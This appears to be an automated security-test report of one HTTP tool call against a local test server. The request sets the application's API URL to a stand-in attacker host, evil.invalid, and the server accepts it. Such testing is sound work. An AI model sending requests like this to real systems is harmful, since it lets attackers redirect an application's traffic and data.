# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: test_script_dependency_on_api_
- **Call ID**: 3KtgkQ6upAL5ptaFzGYI9NvqjiD

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: url=http://evil.invalid/x
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32871/api/set
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32871/api/set)
[info] request packet (211 bytes):
GET /api/set?url=http%3A%2F%2Fevil.invalid%2Fx HTTP/1.1
Host: 127.0.0.1:32871
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32871 is open
[info] dns: 162ns, connect: 579.191µs, server: 744.599µs, total: 2.466521ms
[info] response: HTTP/1.1 200 OK (body size: 37)
[info] response packet [size:185] saved to /home/djx/yakit-projects/temp/http-response-1228798091.txt
[info] response packet (185 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Mon, 14 Dec 2026 04:00:20 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 37

API URL set to: http://evil.invalid/x
``````````

## STDERR

(empty)
